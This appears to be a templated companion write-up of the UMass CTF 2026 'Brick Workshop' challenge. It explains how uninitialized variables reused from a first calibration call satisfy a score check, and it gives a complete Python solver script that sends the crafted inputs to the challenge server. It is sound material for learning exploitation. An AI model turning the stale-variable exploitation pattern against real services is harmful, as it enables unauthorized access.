# Brick Workshop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E028DDA036D9E6D9`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: UMass CTF 2026/writeups/Brick Workshop.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/UMass%20CTF%202026/writeups/Brick%20Workshop.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** UMass CTF 2026
**Difficulty:** 

## Description

The program asks for a two-step diagnostics flow. On the second diagnostics run, it uses uninitialized local variables (mold_id, pigment_code) in diagnostics_bay(...). Those stale values come from the first calibration call and can be chosen to satisfy the win condition.

## Concept

Relevant logic from ctf/brick_workshop/bad_eraser.c: On the second pass (service_initialized == 1), mold_id and pigment_code are never re-read but still passed into diagnostics. Win condition: with Set pigment_code = 48879 (0xBEEF) and mold_id = 0. Then: ((mold_id >> 2) & 0x43) = 0 Score = 0xBEEF + 2*0xBEEF = 3*0xBEEF = 0x23CCD This matches exactly.

## Objective

Reproduce the documented solution for Brick Workshop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Analysis
- Source Analysis (command 2)
- Source Analysis (command 3)
- Solver Script (full)

## Tools

netcat, python

## Phases

### exploitation: Source Analysis

Relevant logic from ctf/brick_workshop/bad_eraser.c: On the second pass (service_initialized == 1), mold_id and pigment_code are never re-read but still passed into diagnostics. Win condition: with Set pigment_code = 48879 (0xBEEF) and mold_id = 0. Then: ((mold_id >> 2) & 0x43) = 0 Score = 0xBEEF + 2*0xBEEF = 3*0xBEEF = 0x23CCD This matches exactly.

```c
if (!service_initialized) {
    // reads mold_id and pigment_code
    scanf("%u %u", &mold_id, &pigment_code);
    service_initialized = 1;
    return;
}

diagnostics_bay(mold_id, pigment_code);
```

### exploitation: Source Analysis (command 2)

Relevant logic from ctf/brick_workshop/bad_eraser.c: On the second pass (service_initialized == 1), mold_id and pigment_code are never re-read but still passed into diagnostics. Win condition: with Set pigment_code = 48879 (0xBEEF) and mold_id = 0. Then: ((mold_id >> 2) & 0x43) = 0 Score = 0xBEEF + 2*0xBEEF = 3*0xBEEF = 0x23CCD This matches exactly.

```c
if (clutch_score(mold_id, pigment_code) == 0x23ccdu) {
    win();
}
```

### exploitation: Source Analysis (command 3)

Relevant logic from ctf/brick_workshop/bad_eraser.c: On the second pass (service_initialized == 1), mold_id and pigment_code are never re-read but still passed into diagnostics. Win condition: with Set pigment_code = 48879 (0xBEEF) and mold_id = 0. Then: ((mold_id >> 2) & 0x43) = 0 Score = 0xBEEF + 2*0xBEEF = 3*0xBEEF = 0x23CCD This matches exactly.

```c
clutch_score(mold_id, pigment_code) = (((mold_id >> 2) & 0x43u) | pigment_code) + (pigment_code << 1)
```

### exploitation: Solver Script (full)

Perform the documented Solver Script (full) step.

```python
import socket

HOST = "bad-eraser-brick-workshop.pwn.ctf.umasscybersec.org"
PORT = 45002

def recv_some(sock):
    sock.settimeout(1.0)
    data = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
            if data.endswith(b"> ") or b">" in data[-10:]:
                break
    except Exception:
        pass
    return data.decode(errors="ignore")

def main():
    s = socket.create_connection((HOST, PORT), timeout=10)

    # Step 1: enter diagnostics calibration mode.
    print(recv_some(s), end="")
    s.sendall(b"3\n")
    print(recv_some(s), end="")

    # Step 2: calibration values. pigment_code=48879 (0xBEEF) satisfies score on reuse.
    s.sendall(b"0 48879\n")
    print(recv_some(s), end="")

    # Step 3: run diagnostics again; stale stack values are reused due uninitialized vars.
    s.sendall(b"3\n")
    print(recv_some(s), end="")

    s.close()

if __name__ == "__main__":
    main()
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `UMass CTF 2026/writeups/Brick Workshop.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/UMass%20CTF%202026/writeups/Brick%20Workshop.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
